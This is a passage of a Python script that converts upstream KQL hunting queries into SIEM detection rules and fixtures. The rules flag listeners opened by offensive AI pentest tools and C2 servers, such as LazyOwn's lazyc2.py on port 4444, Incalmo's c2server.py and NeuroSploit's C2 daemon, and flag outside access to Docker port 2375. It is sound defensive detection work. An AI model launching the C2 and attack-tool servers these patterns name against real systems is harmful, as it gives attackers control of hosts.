                 {"port": port("8787"), "tool": cmd("aria_x", "aria-x")}, "port and tool",
                 desc="Upstream labels a loopback address and a reachable one apart; the address column tells them apart here.")],
            [(["TD_SIEM_U36_ARIA_X"], [lst(0, 8787, "python3", "python -m aria_x serve --host 0.0.0.0 --port 8787", py)]),
             ([], [lst(0, 8788, "python3", "python -m aria_x serve --host 0.0.0.0 --port 8788", py)])]),
        u36("agentic-bug-hunter", "01-agentic-bug-hunter-on-a-host.kql:41-45",
            'LocalPort == 8777 and ActionType == "ListeningConnectionCreated" and InitiatingProcessCommandLine has "hunt_dashboard.py"', [
            rule("AGENTIC_BUG_HUNTER", "Agentic Bug Hunter dashboard listening on port 8777", "MEDIUM", "T1588.002",
                 {"port": port("8777"), "tool": cmd("hunt_dashboard.py")}, "port and tool")],
            [(["TD_SIEM_U36_AGENTIC_BUG_HUNTER"], [lst(0, 8777, "python3", "python3 bughunter/tools/hunt_dashboard.py serve", py)]),
             ([], [lst(0, 8778, "python3", "python3 bughunter/tools/hunt_dashboard.py serve", py)])]),
        u36("artex", "28-artex-running-on-a-monitored-host.kql:44-52", '(LocalPort == 8789 and InitiatingProcessFileName =~ "artex-runner")', [
            rule("ARTEX", "ARTEX console, recording proxy, sandbox runner or egress proxy listening on its port", "MEDIUM", "T1588.002",
                 {"ui": port("8787", "8788"), "artex": [[c("name", [], "artex")], [c("path", ["endswith"], "/artex")]],
                  "runner_port": port("8789"), "runner": fname("artex-runner"),
                  "egress_port": port("3128", "1080"), "egress": fname("artex-egress-proxy")},
                 "(ui and artex) or (runner_port and runner) or (egress_port and egress)",
                 desc="Hunt 20's branch (any listener on 8787, 8790 or 8890) is the artex_console_listening query of "
                      "frameworks/artex/osquery/artex.conf and is ported with that pack, not here.")],
            [(["TD_SIEM_U36_ARTEX"], [lst(0, 8787, "artex", "/app/artex serve", "/app/artex")]),
             (["TD_SIEM_U36_ARTEX"], [lst(0, 8789, "artex-runner", "artex-runner", "/usr/local/bin/artex-runner")]),
             (["TD_SIEM_U36_ARTEX"], [lst(0, 3128, "artex-egress-pr", "artex-egress-proxy", "/usr/local/bin/artex-egress-proxy")]),
             ([], [lst(0, 8789, "artex", "/app/artex serve", "/app/artex")]),
             ([], [lst(0, 8787, "artex-runner", "artex-runner", "/usr/local/bin/artex-runner")])]),
        u36("autopt", "01-autopt-on-a-host.kql:22-25", 'where InitiatingProcessFileName startswith "python" and InitiatingProcessCommandLine has "app.py"', [
            rule("AUTOPT", "Python app.py listening on port 5000 (possible AutoPT console)", "LOW", "T1059.006",
                 {"port": port("5000"), "python": fname_re(r"python[^/\\]*"), "tool": cmd("app.py")}, "port and python and tool")],
            [(["TD_SIEM_U36_AUTOPT"], [lst(0, 5000, "python3", "python app.py", py)]),
             ([], [lst(0, 5000, "python3", "python main.py", py)])]),
        u36("breachweave", "01-breachweave-on-a-host.kql:17,30-36",
            'InitiatingProcessCommandLine has "apps/cli/src/main.ts web" or InitiatingProcessFileName in~ (Binaries)', [
            rule("BREACHWEAVE", "BreachWeave console listening (bun main.ts web or a tch-agent binary)", "MEDIUM", "T1588.002",
                 {"lp": lp, "web": cmd("apps/cli/src/main.ts web"),
                  "bin": fname("tch-agent-linux-x64", "tch-agent-darwin-arm64", "tch-agent-darwin-x64", "tch-agent-windows-x64.exe")},
                 "lp and (web or bin)")],
            [(["TD_SIEM_U36_BREACHWEAVE"], [lst(0, 3000, "bun", "bun run apps/cli/src/main.ts web", "/usr/local/bin/bun", "127.0.0.1")]),
             (["TD_SIEM_U36_BREACHWEAVE"], [lst(0, 3000, "tch-agent-linux", "tch-agent-linux-x64 web",
                                               "/root/.tch-agent/runtime/self/tch-agent-linux-x64", "127.0.0.1")]),
             ([], [lst(0, 3000, "bun", "bun run apps/cli/src/main.ts serve", "/usr/local/bin/bun", "127.0.0.1")])]),
        u36("burp-ai-agent", "01-burp-ai-agent-on-a-host.kql:17,37-41", 'LocalPort == 9876 and InitiatingProcessFileName in~ (JavaNames)', [
            rule("BURP_AI_AGENT", "Burp's Java process listening on port 9876 (Custom AI Agent MCP server)", "LOW", "T1588.002",
                 {"port": port("9876"), "java": fname("java", "java.exe", "javaw.exe", "BurpSuitePro", "BurpSuitePro.exe",
                                                       "BurpSuiteCommunity", "BurpSuiteCommunity.exe")}, "port and java",
                 desc="A non-loopback address means the extension's external access is on.")],
            [(["TD_SIEM_U36_BURP_AI_AGENT"], [lst(0, 9876, "java", "java -jar burpsuite_pro.jar", "/usr/lib/jvm/java-21/bin/java", "127.0.0.1")]),
             ([], [lst(0, 9877, "java", "java -jar burpsuite_pro.jar", "/usr/lib/jvm/java-21/bin/java", "127.0.0.1")])]),
        u36("blitzstrike", "01-blitzstrike-on-a-host.kql:34-38", 'ActionType == "ListeningConnectionCreated" and InitiatingProcessCommandLine has "blitzstrike"', [
            rule("BLITZSTRIKE", "Blitz Strike callback listener opened", "MEDIUM", "T1588.002",
                 {"lp": lp, "tool": cmd("blitzstrike")}, "lp and tool")],
            [(["TD_SIEM_U36_BLITZSTRIKE"], [lst(0, 41234, "node", "node /usr/lib/node_modules/blitzstrike/dist/index.js serve --mcp", "/usr/bin/node")]),
             ([], [lst(0, 41234, "node", "node /srv/app/dist/index.js serve", "/usr/bin/node")])]),
        u36("cairn", "03-cairn-server-dispatcher-and-workers-on-a-host.kql:32-37", 'ActionType == "ListeningConnectionCreated" and LocalPort == 8000', [
            rule("CAIRN", "cairn or uvicorn server listening on port 8000 (Cairn server)", "LOW", "T1588.002",
                 {"port": port("8000"), "tool": cmd("cairn", "uvicorn")}, "port and tool")],
            [(["TD_SIEM_U36_CAIRN"], [lst(0, 8000, "cairn", "/usr/local/bin/python /usr/local/bin/cairn serve", "/usr/local/bin/python3.12")]),
             ([], [lst(0, 8001, "cairn", "/usr/local/bin/python /usr/local/bin/cairn serve", "/usr/local/bin/python3.12")])]),
        u36("chying-agent", "01-chying-agent-on-a-host.kql:38-43", "LocalPort in (8089, 8766)", [
            rule("CHYING_AGENT", "Ghidra MCP services of the CHYing-agent tools container listening on 8089 or 8766", "MEDIUM", "T1588.002",
                 {"port": port("8089", "8766"), "tool": cmd("GhidraMCPHeadlessServer", "bridge_mcp_ghidra.py")}, "port and tool")],
            [(["TD_SIEM_U36_CHYING_AGENT"], [lst(0, 8766, "python3", "python3 bridge_mcp_ghidra.py --mcp-host 0.0.0.0 --mcp-port 8766", py)]),
             ([], [lst(0, 8767, "python3", "python3 bridge_mcp_ghidra.py --mcp-host 0.0.0.0 --mcp-port 8767", py)])]),
        u36("clearwing", "01-clearwing-on-a-host.kql:34-38", 'LocalPort in (8899, 8787) and InitiatingProcessCommandLine has "clearwing"', [
            rule("CLEARWING", "Clearwing web UI or webhook listening on 8899 or 8787", "MEDIUM", "T1588.002",
                 {"port": port("8899", "8787"), "tool": cmd("clearwing")}, "port and tool",
                 desc="The hunt's second listener branch (ports 9999 to 10008 on a device that ran Clearwing) needs that device's "
                      "process events and is not ported.")],
            [(["TD_SIEM_U36_CLEARWING"], [lst(0, 8899, "clearwing", "/opt/cw/.venv/bin/python /opt/cw/.venv/bin/clearwing webui", py)]),
             ([], [lst(0, 8898, "clearwing", "/opt/cw/.venv/bin/python /opt/cw/.venv/bin/clearwing webui", py)])]),
        u36("cyber-harness", "01-cyber-harness-on-a-host.kql:20-21,45-49",
            'ActionType == "ListeningConnectionCreated" and InitiatingProcessFileName in~ (Names)', [
            rule("CYBER_HARNESS", "cyber-harness binary listening (Hub 8080, IOA 8765 by default)", "MEDIUM", "T1588.002",
                 {"lp": lp, "bin": fname("cyber-scan", "cyber-scan.exe", "cyber-harness", "cyber-harness.exe", "cyber-audit", "cyber-audit.exe",
                                          "aiscan", "aiscan.exe", "aiscan-full", "aiscan-full.exe")}, "lp and bin")],
            [(["TD_SIEM_U36_CYBER_HARNESS"], [lst(0, 8080, "cyber-harness", "cyber-harness hub", "/usr/local/bin/cyber-harness")]),
             ([], [lst(0, 8080, "cyber-scanner", "cyber-scanner hub", "/usr/local/bin/cyber-scanner")])]),
        u36("cyberstrikeai", "05-cyberstrikeai-console-on-your-network.kql:31-35",
            'InitiatingProcessFileName in~ ("cyberstrike-ai", "cyberstrike-ai.exe")', [
            rule("CYBERSTRIKEAI", "CyberStrikeAI listener (console or C2)", "MEDIUM", "T1588.002",
                 {"lp": lp, "bin": fname("cyberstrike-ai", "cyberstrike-ai.exe")}, "lp and bin")],
            [(["TD_SIEM_U36_CYBERSTRIKEAI"], [lst(0, 8080, "cyberstrike-ai", "./cyberstrike-ai", "/opt/CyberStrikeAI/cyberstrike-ai")]),
             ([], [lst(0, 8080, "cyberstrike", "./cyberstrike", "/opt/CyberStrikeAI/cyberstrike")])]),
        u36("h-pentest", "01-h-pentest-on-a-host.kql:27-32",
            '(LocalPort == 5173 and InitiatingProcessCommandLine has "vite" and InitiatingProcessCommandLine has "0.0.0.0")', [
            rule("H_PENTEST", "Possible H-Pentest API (uvicorn app.main:app on 8000) or console (vite on 0.0.0.0:5173) listening", "LOW", "T1588.002",
                 {"web": [[c("port", ["num"], "8000"), c("cmdline", ["contains"], "uvicorn"), c("cmdline", ["contains"], "app.main:app")],
                          [c("port", ["num"], "5173"), c("cmdline", ["contains"], "vite"), c("cmdline", ["contains"], "0.0.0.0")]]}, "web")],
            [(["TD_SIEM_U36_H_PENTEST"], [lst(0, 8000, "python3", "python3 -m uvicorn app.main:app --host 0.0.0.0 --port 8000", py)]),
             (["TD_SIEM_U36_H_PENTEST"], [lst(0, 5173, "node", "node node_modules/.bin/vite --host 0.0.0.0", "/usr/bin/node")]),
             ([], [lst(0, 5173, "node", "node node_modules/.bin/vite --host 127.0.0.1", "/usr/bin/node", "127.0.0.1")])]),
        u36("echidna", "01-echidna-server-on-a-host.kql:23-28", 'InitiatingProcessCommandLine has "bin/www"', [
            rule("ECHIDNA", "Node bin/www listening on Echidna's ports 8888 or 8889", "LOW", "T1059.004",
                 {"port": port("8888", "8889"), "tool": cmd("bin/www")}, "port and tool")],
            [(["TD_SIEM_U36_ECHIDNA"], [lst(0, 8888, "node", "node ./bin/www", "/usr/bin/node")]),
             ([], [lst(0, 3000, "node", "node ./bin/www", "/usr/bin/node")])]),
        u36("ghostcrew-pentestagent", "03-ghostcrew-pentestagent-mcp-server-and-browser.kql:15-27",
            r'matches regex @"pentestagent\s+mcp_server\s.*--type\s+sse"', [
            rule("GHOSTCREW_PENTESTAGENT", "PentestAgent MCP server (mcp_server --type sse) listening", "MEDIUM", "T1071.001",
                 {"lp": lp, "tool": [[c("cmdline", ["re"], r"pentestagent\s+mcp_server\s.*--type\s+sse")]]}, "lp and tool",
                 desc="Upstream joins the listener's process id to the process event with this command line; the listener's own "
                      "cmdline is that command line. Its InboundConnectionAccepted half needs the process and is not ported.")],
            [(["TD_SIEM_U36_GHOSTCREW_PENTESTAGENT"], [lst(0, 8080, "pentestagent", "/opt/pa/.venv/bin/python /opt/pa/.venv/bin/pentestagent mcp_server --type sse", py)]),
             ([], [lst(0, 8080, "pentestagent", "/opt/pa/.venv/bin/python /opt/pa/.venv/bin/pentestagent mcp_server --type stdio", py)])]),
        u36("hermes", "04-hermes-consoles-telegram-and-exposed-results.kql:27-31", "LocalPort in (8878, 9119)", [
            rule("HERMES", "Hermes web UI or dashboard listening on 8878 or 9119", "MEDIUM", "T1071.001",
                 {"port": port("8878", "9119"), "tool": [[c("cmdline", ["re"], r"hermes|/\.hermes/")]]}, "port and tool")],
            [(["TD_SIEM_U36_HERMES"], [lst(0, 9119, "python3", "/root/.hermes/venv/bin/python -m hermes dashboard", py)]),
             ([], [lst(0, 9120, "python3", "/root/.hermes/venv/bin/python -m hermes dashboard", py)])]),
        u36("hexstrike", "03-hexstrike-server-on-a-host.kql:31-36", 'LocalPort == 8888 and InitiatingProcessFileName startswith "python"', [
            rule("HEXSTRIKE", "Python listening on port 8888, not Jupyter or TensorBoard (possible HexStrike server)", "LOW", "T1588.002",
                 {"port": port("8888"), "python": fname_re(r"python[^/\\]*"),
                  "notebook": cmd("jupyter", "ipykernel", "notebook", "jupyterlab", "voila", "tensorboard")}, "port and python and not notebook")],
            [(["TD_SIEM_U36_HEXSTRIKE"], [lst(0, 8888, "python3", "python3 hexstrike_server.py", py)]),
             ([], [lst(0, 8888, "python3", "python3 -m jupyter notebook --ip 0.0.0.0", py)])]),
        u36("incalmo", "01-incalmo-c2-on-a-host.kql:24-29", 'InitiatingProcessCommandLine has "c2server.py" or DeviceName in (C2Devices)', [
            rule("INCALMO", "Incalmo C2 server (c2server.py) listening on port 8888", "MEDIUM", "T1071.001",
                 {"port": port("8888"), "tool": cmd("c2server.py")}, "port and tool",
                 desc="The hunt's other alternative (any 8888 listener on a device that ran the C2) needs that device's process events and is not ported.")],
            [(["TD_SIEM_U36_INCALMO"], [lst(0, 8888, "python3", "python3 incalmo/c2server/c2server.py", py)]),
             ([], [lst(0, 8889, "python3", "python3 incalmo/c2server/c2server.py", py)])]),
        u36("lazyown", "01-lazyown-on-a-host.kql:37-42", 'InitiatingProcessCommandLine has_any ("lazyc2.py", "lazyown_mcp.py")', [
            rule("LAZYOWN", "LazyOwn C2 or MCP server listening", "MEDIUM", "T1071.001",
                 {"lp": lp, "tool": cmd("lazyc2.py", "lazyown_mcp.py")}, "lp and tool",
                 desc="The branch's c2.lazyown.org lookup is TD_DNS_QUERY_LAZYOWN_DNS_C2.")],
            [(["TD_SIEM_U36_LAZYOWN"], [lst(0, 4444, "python3", "python3 lazyc2.py 4444 user pass", py)]),
             ([], [lst(0, 4444, "python3", "python3 lazyown.py", py)])]),
        u36("mcp-kali-server", "01-mcp-kali-server-on-a-host.kql:33-39", 'and (LocalPort == 5000 or InitiatingProcessCommandLine contains "--port")', [
            rule("MCP_KALI_SERVER", "Python server.py listening on 5000 or a --port (possible MCP Kali Server)", "LOW", "T1588.002",
                 {"lp": lp, "srv": [[c("cmdline", ["contains"], "server.py"), c("path", ["contains"], "python")]],
                  "p5000": port("5000"), "flag": cmd("--port")}, "lp and srv and (p5000 or flag)")],
            [(["TD_SIEM_U36_MCP_KALI_SERVER"], [lst(0, 5000, "python3", "python3 server.py --ip 0.0.0.0", py)]),
             (["TD_SIEM_U36_MCP_KALI_SERVER"], [lst(0, 6000, "python3", "python3 server.py --port 6000", py)]),
             ([], [lst(0, 6000, "python3", "python3 server.py --ip 0.0.0.0", py)])]),
        u36("numasec", "01-numasec-on-a-host.kql:28-32", 'InitiatingProcessFileName in~ ("numasec", "numasec.exe")', [
            rule("NUMASEC", "numasec API listening", "MEDIUM", "T1588.002", {"lp": lp, "bin": fname("numasec", "numasec.exe")}, "lp and bin",
                 desc="Upstream labels a loopback address and a network address apart; the address column tells them apart here.")],
            [(["TD_SIEM_U36_NUMASEC"], [lst(0, 8000, "numasec", "numasec serve", "/usr/local/bin/numasec", "127.0.0.1")]),
             ([], [lst(0, 8000, "numa", "numa serve", "/usr/local/bin/numa", "127.0.0.1")])]),
        u36("neurosploit", "01-neurosploit-on-a-host.kql:35-41",
            '(LocalPort == 4173 and InitiatingProcessFileName in~ ("node", "node.exe") and InitiatingProcessCommandLine has "server.js")', [
            rule("NEUROSPLOIT_CONSOLE", "node server.js listening on port 4173 (possible NeuroSploit console)", "LOW", "T1588.002",
                 {"port": port("4173"), "node": fname("node", "node.exe"), "tool": cmd("server.js")}, "port and node and tool"),
            rule("NEUROSPLOIT", "Listener opened by a neurosploit binary", "MEDIUM", "T1588.002",
                 {"lp": lp, "bin": fname("neurosploit", "neurosploit.exe")}, "lp and bin")],
            [(["TD_SIEM_U36_NEUROSPLOIT_CONSOLE"], [lst(0, 4173, "node", "node server.js", "/usr/bin/node")]),
             ([], [lst(0, 4174, "node", "node server.js", "/usr/bin/node")]),
             (["TD_SIEM_U36_NEUROSPLOIT"], [lst(0, 43001, "neurosploit", "neurosploit c2 daemon --port 0 --dir /tmp/ns", "/usr/local/bin/neurosploit")]),
             ([], [lst(0, 43001, "neuro", "neuro daemon", "/usr/local/bin/neuro")])]),
        u36("nyxstrike", "01-nyxstrike-on-a-host.kql:39-42", 'LocalPort == 8888 and InitiatingProcessCommandLine has "nyxstrike_server.py"', [
            rule("NYXSTRIKE", "NyxStrike server listening on port 8888", "MEDIUM", "T1588.002",
                 {"port": port("8888"), "tool": cmd("nyxstrike_server.py")}, "port and tool")],
            [(["TD_SIEM_U36_NYXSTRIKE"], [lst(0, 8888, "python3", "python3 nyxstrike_server.py", py)]),
             ([], [lst(0, 8889, "python3", "python3 nyxstrike_server.py", py)])]),
        u36("openhack", "01-openhack-on-a-host.kql:48-52", 'LocalPort == 6969 and InitiatingProcessFileName has "openhack"', [
            rule("OPENHACK", "OpenHack v2 dashboard listening on port 6969", "MEDIUM", "T1588.002",
                 {"port": port("6969"), "bin": fname_re(r"[^/\\]*openhack[^/\\]*")}, "port and bin",
                 desc="KQL has is a whole-term match; this matches openhack anywhere in the file name.")],
            [(["TD_SIEM_U36_OPENHACK"], [lst(0, 6969, "openhack", "openhack dashboard", "/usr/local/bin/openhack")]),
             ([], [lst(0, 6970, "openhack", "openhack dashboard", "/usr/local/bin/openhack")])]),
        u36("pentest-agent-suite", "01-pentest-agent-suite-on-a-host.kql:42-46", 'ActionType == "ListeningConnectionCreated" and LocalPort == 9377', [
            rule("PENTEST_AGENT_SUITE", "Listener on port 9377 (Camoufox REST server of Pentest Agent Suite)", "LOW", "T1588.002",
                 {"port": port("9377")}, "port", desc="Upstream keys on the port alone.")],
            [(["TD_SIEM_U36_PENTEST_AGENT_SUITE"], [lst(0, 9377, "python3", "python3 camoufox_server.py", py)]),
             ([], [lst(0, 9378, "python3", "python3 camoufox_server.py", py)])]),
        u36("pentest-harness", "01-pentest-harness-on-a-host.kql:29-33", 'ActionType == "ListeningConnectionCreated" and LocalPort == 2323', [
            rule("PENTEST_HARNESS", "node listening on port 2323 (Pentest Harness web UI port)", "LOW", "T1588.002",
                 {"port": port("2323"), "node": fname("node", "node.exe")}, "port and node")],
            [(["TD_SIEM_U36_PENTEST_HARNESS"], [lst(0, 2323, "node", "node dist/web.js", "/usr/bin/node")]),
             ([], [lst(0, 2323, "python3", "python3 -m http.server 2323", py)])]),
        u36("pentestcode", "01-pentestcode-on-a-host.kql:37-42", 'where ActionType == "ListeningConnectionCreated" or LocalPort == 4096', [
            rule("PENTESTCODE", "PentestCode server listening (4096 by default)", "MEDIUM", "T1588.002",
                 {"lp": lp, "bin": fname("pentestcode", "pentestcode.exe")}, "lp and bin",
                 desc="The branch's LocalPort == 4096 alternative also takes connection events, which a listening_ports row is not.")],
            [(["TD_SIEM_U36_PENTESTCODE"], [lst(0, 4096, "pentestcode", "pentestcode serve", "/usr/local/bin/pentestcode", "127.0.0.1")]),
             ([], [lst(0, 4096, "opencode", "opencode serve", "/usr/local/bin/opencode", "127.0.0.1")])]),
        u36("pentesterflow", "01-pentesterflow-on-a-host.kql:21,34-39", "where InitiatingProcessFileName in~ (PfNames)", [
            rule("PENTESTERFLOW", "PentesterFlow Burp bridge listening (127.0.0.1:9999 by default)", "MEDIUM", "T1588.002",
                 {"lp": lp, "bin": fname("pentesterflow", "pentesterflow.exe", "pentesterflow-browser-mcp")}, "lp and bin",
                 desc="The branch's LocalPort == 9999 alternative also takes connection events, which a listening_ports row is not.")],
            [(["TD_SIEM_U36_PENTESTERFLOW"], [lst(0, 9999, "pentesterflow-b", "pentesterflow-browser-mcp",
                                                 "/usr/local/bin/pentesterflow-browser-mcp", "127.0.0.1")]),
             ([], [lst(0, 9999, "pentester", "pentester", "/usr/local/bin/pentester", "127.0.0.1")])]),
        u36("vigilo", "01-vigilo-on-a-host.kql:35-40", 'LocalPort in (8080, 8081) and InitiatingProcessCommandLine has "src.webapi.main"', [
            rule("VIGILO", "Vigilo API (src.webapi.main) listening on 8080 or 8081", "MEDIUM", "T1588.002",
                 {"port": port("8080", "8081"), "tool": cmd("src.webapi.main")}, "port and tool")],
            [(["TD_SIEM_U36_VIGILO"], [lst(0, 8080, "python3", "python3 -m src.webapi.main", py)]),
             ([], [lst(0, 8082, "python3", "python3 -m src.webapi.main", py)])]),
        u36("zerosecurity", "01-zerosecurity-on-a-host.kql:16-17,44-50",
            'InitiatingProcessFileName in~ (ZeroImages) or InitiatingProcessCommandLine contains "0.js"', [
            rule("ZEROSECURITY", "0security console listening on port 48123", "MEDIUM", "T1588.002",
                 {"port": port("48123"),
                  "bin": fname("0security", "0security-linux-x64", "0security-linux-arm64", "0security-darwin-arm64", "0security-windows-x64.exe",
                               "0-linux-x64", "0-linux-arm64", "0-darwin-arm64", "0-windows-x64.exe"),
                  "js": cmd("0.js")}, "port and (bin or js)",
                 desc="Address 0.0.0.0 means server mode.")],
            [(["TD_SIEM_U36_ZEROSECURITY"], [lst(0, 48123, "0security-linu", "0security-linux-x64 serve", "/usr/local/bin/0security-linux-x64")]),
             (["TD_SIEM_U36_ZEROSECURITY"], [lst(0, 48123, "node", "node /opt/0/0.js", "/usr/bin/node")]),
             ([], [lst(0, 48124, "0security-linu", "0security-linux-x64 serve", "/usr/local/bin/0security-linux-x64")])]),
        u36("sapper-v2", "01-sapper-v2-on-a-host.kql:40-45", r'matches regex @"(^|[/\s])sapper(\.py)?\s(.*\s)?view\s(.*\s)?--serve"', [
            rule("SAPPER_V2", "sapper-v2 board (sapper view --serve) listening", "MEDIUM", "T1059.004",
                 {"lp": lp, "tool": [[c("cmdline", ["re"], r"(^|[/\s])sapper(\.py)?\s(.*\s)?view\s(.*\s)?--serve")]]}, "lp and tool")],
            [(["TD_SIEM_U36_SAPPER_V2"], [lst(0, 8000, "python3", "python3 sapper.py view run1 --serve", py)]),
             ([], [lst(0, 8000, "python3", "python3 sapper.py view run1", py)])]),
        u36("virga", "01-virga-on-a-host.kql:14,33-39",
            'where InitiatingProcessFileName in~ (VirgaBinaries) or InitiatingProcessFileName startswith "virga-server-"', [
            rule("VIRGA", "Port opened by the Virga server (8443, 8080, 8444, 50012 by default)", "MEDIUM", "T1071.001",
                 {"lp": lp, "bin": fname("virga-server", "virga-cli", "virga-mcp-stdio", "virga-server.exe", "virga-cli.exe"),
                  "build": fname_re(r"virga-server-[^/\\]*")}, "lp and (bin or build)")],
            [(["TD_SIEM_U36_VIRGA"], [lst(0, 8443, "virga-server", "./virga-server", "/opt/virga/virga-server")]),
             (["TD_SIEM_U36_VIRGA"], [lst(0, 8443, "virga-server-li", "./virga-server-linux-amd64", "/opt/virga/virga-server-linux-amd64")]),
             ([], [lst(0, 8443, "virga", "./virga", "/opt/virga/virga")])]),
    ]

    # U37: InboundConnectionAccepted branches keyed on the local port and a public peer
    # alone, as a flow (EVE flow event or pcap stream; Zeek conn) to that port from
    # outside %home_net%. The listening process is not on a flow record.
    def u37(fw, ref, anchor, rid, title, attack, ports, desc, ip_in="198.51.100.7"):
        suri = own(f"TD_SIEM_U37_{rid}_SURI", title + " (Suricata or pcap flow)", "MEDIUM", attack,
                   {"product": "suricata", "category": "network"},
                   {"flow": [[c("event_type", ["cased"], "flow")]], "typed": [[c("event_type", ["re"], ".")]],
                    "port": [[c("dest_port", ["num"], *ports)]], "home": [[c("src_ip", ["cidr", "expand"], "%home_net%")]]},
                   "(flow or not typed) and port and not home", None, desc=desc + " The EVE flow is not checked for a completed handshake.")
        zeek = own(f"TD_SIEM_U37_{rid}_ZEEK", title + " (Zeek conn)", "MEDIUM", attack, {"product": "zeek", "category": "network"},
                   {"port": [[c("id.resp_p", ["num"], *ports), c("conn_state", ["cased"], *ESTABLISHED)]],
                    "home": [[c("id.orig_h", ["cidr", "expand"], "%home_net%")]]}, "port and not home", None, desc=desc)
        p = int(ports[0])
        return dict(unit="U37", ref=FSH + fw + "/sentinel/hunting/" + ref, anchor=anchor, rules=[suri, zeek], fixtures=[
            ([suri["id"]], [ev(0, "flow", src_ip=ip_in, dest_ip="10.0.0.20", dest_port=p, flow={"pkts_toserver": 3, "state": "closed"})]),
            ([], [ev(0, "flow", src_ip="10.0.0.9", dest_ip="10.0.0.20", dest_port=p, flow={"pkts_toserver": 3, "state": "closed"})]),
            ([], [ev(0, "flow", src_ip=ip_in, dest_ip="10.0.0.20", dest_port=p + 1, flow={"pkts_toserver": 3, "state": "closed"})]),
            ([zeek["id"]], [zk("conn", 0, id__orig_h=ip_in, id__resp_p=p, proto="tcp", conn_state="SF")]),
            ([], [zk("conn", 0, id__orig_h="192.168.1.9", id__resp_p=p, proto="tcp", conn_state="SF")]),
            ([], [zk("conn", 0, id__orig_h=ip_in, id__resp_p=p, proto="tcp", conn_state="S0")])])

    out += [
        u37("hermes", "03-carbonato-docker-worm-running-hermes.kql:32-39",
            '(ActionType == "InboundConnectionAccepted" and LocalPort == 2375 and RemoteIPType == "Public")', "HERMES_DOCKER_API",
            "Docker API port 2375 reached from outside the home network (Carbonato worm entry)", "T1610", ["2375"],
            "The hunt's other half (one host connecting out to 2375 on 20 or more peers) is a count over outbound connections and is not ported here."),
        u37("sage-mythic", "03-sage-mythic-phoenix-and-model-traffic-in-web-and-proxy-logs.kql:27-31",
            'ActionType == "InboundConnectionAccepted" and LocalPort in (6006, 4317) and RemoteIPType == "Public"', "SAGE_PHOENIX",
            "Connection to the Phoenix ports 6006 or 4317 from outside the home network (Sage)", "T1071.001", ["6006", "4317"],
            "TensorBoard also uses 6006 and any OpenTelemetry collector 4317."),
    ]
    return out


KQL_FIXTURES = "tests/kql/fixtures/"


def kql_lines(rows, case):
    """Upstream KQL test rows (tests/kql/README.md) as adapter lines: each table to
    the record AgentDFIR reads for it. _ago (default 10m) sets the time."""
    def ago(r):
        v = r.get("_ago", "10m")
        return 30 * 86400 - int(v[:-1]) * {"s": 1, "m": 60, "h": 3600, "d": 86400}[v[-1]]
    out = []
    for table, rs in sorted(rows.items()):
        for r in rs:
            r = {k: (str(v).replace("{case}", case) if isinstance(v, str) else v) for k, v in r.items()}
            s = ago(r)
            if table == "DeviceProcessEvents":
                out.append(winx(s, 1, {"Image": r.get("FileName", ""), "CommandLine": r.get("ProcessCommandLine", ""), "User": r.get("AccountName", ""),
                                       "ParentImage": r.get("InitiatingProcessFileName", "")}, computer=r.get("DeviceName", case), sysmon=True))
            elif table == "DeviceFileEvents":  # Sysmon has no rename: a file renamed into a folder is created there
                eid = {"FileCreated": 11, "FileModified": 11, "FileRenamed": 11, "FileDeleted": 23}[r["ActionType"]]
                out.append(winx(s, eid, {"Image": r.get("InitiatingProcessFileName", ""), "TargetFilename": r["FolderPath"]},
                                computer=r.get("DeviceName", case), sysmon=True))
            elif table in ("W3CIISLog", "AGWAccessLogs", "AppServiceHTTPLogs"):
                f = {"W3CIISLog": ("cIP", "csUriStem", "scStatus", "csMethod", "csUserAgent"),
                     "AGWAccessLogs": ("ClientIp", "RequestUri", "HttpStatus", "HttpMethod", "UserAgent"),
                     "AppServiceHTTPLogs": ("CIp", "CsUriStem", "ScStatus", "CsMethod", "UserAgent")}[table]
                out.append(web(s, r[f[0]], r[f[1]], r.get(f[2], 200), (r.get(f[4]) or "-").replace("+", " "), r.get(f[3]) or "GET"))
            else:
                sys.exit(f"{case}: KQL table {table} has no mapping")
    return out


def kql_cases(td, unit, rel, rules, skip=None, differ=None):
    """Every case of an upstream KQL fixture file: the port's rules (any of them)
    must fire exactly when upstream expects the query to return the case, except
    the cases in skip (not judged, with the reason) and differ (the port's known
    difference, with the reason)."""
    skip, differ, out = skip or {}, differ or {}, []
    for n, line in enumerate((td / KQL_FIXTURES / rel).read_text(encoding="utf-8").splitlines(), 1):
        d = json.loads(line)
        if d["name"] in skip:
            continue
        want = d["expected"] != (d["name"] in differ)
        out.append({"unit": unit, "case": f"{KQL_FIXTURES}{rel}:{n} {d['name']}", "any": rules, "expect": want,
                    "upstream_expected": d["expected"], "lines": kql_lines(d["rows"], f"case{n}")})
    names = {json.loads(l)["name"] for l in (td / KQL_FIXTURES / rel).read_text(encoding="utf-8").splitlines()}
    if (set(skip) | set(differ)) - names:
        sys.exit(f"{unit}: {rel} has no case {sorted((set(skip) | set(differ)) - names)}")
    return out


# Units this PR does not port, with the reason (inventory and the PR report).
SIEM_UNSUPPORTED = {
    "U44": (FSH + "hacksynth/sentinel/hunting/02-hacksynth-network-and-target-logs.kql",
            "the authlog adapter keeps no fields of an sshd line in Raw (user, address and port are not readable by a rule)"),
    "U45": (FSH + "virga/sentinel/hunting/04-executables-with-an-embedded-model-on-the-network.kql",
            "keys on the executable's size (InitiatingProcessFileSize, FileSize over 1.5 GB); no AgentDFIR host adapter records a file size"),
}


def convert_siem(td, blobs, td_commit, valid_attack, version, attribution):
    """The SIEM port pack, its fixtures and the upstream files it reads."""
    rules, fixtures, uses = [], [], {}
    for u in siem_ports(td):
        path = u["ref"].split(":")[0]
        if path not in blobs or u["anchor"] not in (td / path).read_text(encoding="utf-8"):
            sys.exit(f"{u['unit']}: {u['ref']} no longer holds {u['anchor']!r}; re-port it")
        ids = [r["id"] for r in u["rules"]]
        uses.setdefault(path, {})[u["unit"]] = ids
        for r in u["rules"]:
            m = {"type": "fields"}
            if r.get("ls"):
                m.update(logsource=r["ls"], selections=r["sels"], condition=r["cond"])
            if r.get("corr"):
                m["correlation"] = r["corr"]
            extra = u.get("refs", []) + r.get("refs", [])
            refs = [u["ref"]] + extra
            for x in extra:
                p = x.split(":")[0]
                if p not in blobs:
                    sys.exit(f"{r['id']}: {x} is not an upstream file")
                uses.setdefault(p, {}).setdefault(u["unit"], []).append(r["id"])
            rules.append({"id": r["id"], "title": r["title"], "severity": r["sev"], "confidence": "low",
                          "description": f"Hand port of ThreatDefence {u['ref']} (ledger unit {u['unit']}); the upstream logic is read as data and not run."
                                         + (" " + r["desc"] if r.get("desc") else ""),
